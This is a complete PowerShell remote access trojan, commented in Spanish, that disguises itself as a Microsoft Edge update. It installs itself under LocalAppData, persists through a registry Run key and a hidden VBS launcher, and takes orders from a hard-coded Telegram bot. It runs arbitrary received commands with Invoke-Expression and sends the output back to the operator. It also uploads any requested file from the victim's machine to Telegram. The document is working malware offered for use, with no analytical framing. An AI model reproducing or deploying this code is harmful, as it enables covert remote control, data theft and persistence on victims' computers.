$TOK  = '9181149742:AAH1St2BXhpRxURps_cwvKVWnoSz-_-g_Gc'                 # bot propio de ESTE equipo
$CHAT = '8850750237'           						 # topic de ESTE equipo
$dir  = "$env:LOCALAPPDATA\Microsoft\EdgeUpdate\X"
$self = "$dir\update.ps1"
$vbs  = "$dir\g.vbs"
$off  = "$dir\.o"

if (-not (Test-Path $dir)) { New-Item $dir -ItemType Directory -Force | Out-Null }

$mtx = New-Object Threading.Mutex($false, 'EdgeUpd9')
if (-not $mtx.WaitOne(0)) { exit }

if ($PSCommandPath -ne $self) {
    Copy-Item $PSCommandPath $self -Force
    Set-Content $vbs "CreateObject(""WScript.Shell"").Run ""powershell -NoP -W Hidden -Ep Bypass -File """"$self"""""",0"
    New-ItemProperty 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' -Name 'EdgeUpdate' `
        -Value "wscript.exe `"$vbs`"" -PropertyType String -Force | Out-Null
    Start-Process wscript.exe $vbs
    exit
}

function Reply([string]$t) {
    if (-not $t) { $t = 'ok' }
    if ($t.Length -gt 3500) { $t = $t.Substring(0,3500) + "`n[...]" }
    Invoke-RestMethod "https://api.telegram.org/bot$TOK/sendMessage" -Method Post `
        -Body @{ chat_id = $CHAT; text = $t } -TimeoutSec 15 | Out-Null
}

while ($true) {
    $o = if (Test-Path $off) { [int](Get-Content $off) } else { 0 }
    try { $r = Invoke-RestMethod "https://api.telegram.org/bot$TOK/getUpdates?offset=$($o+1)&timeout=30" -TimeoutSec 45 }
    catch { Start-Sleep 15; continue }

    foreach ($u in $r.result) {
        $o = $u.update_id; $o | Set-Content $off
        if ($u.message.chat.id -ne $CHAT) { continue }
        $c = $u.message.text

        if ($c -eq 'die') { Reply 'chau'; Remove-ItemProperty 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' -Name 'EdgeUpdate' -EA 0; exit }
        if ($c -match '^sleep (\d+)') { Start-Sleep ([int]$matches[1]); Reply "dormi $($matches[1])s"; continue }
        if ($c -match '^up (.+)$') {
            try { curl.exe -s -F chat_id=$CHAT -F document=@"$($matches[1])" "https://api.telegram.org/bot$TOK/sendDocument" | Out-Null; Reply 'enviado' }
            catch { Reply "ERR: $_" }
            continue
        }

        try { Reply ((Invoke-Expression $c 2>&1 | Out-String)) } catch { Reply "ERR: $_" }
    }
}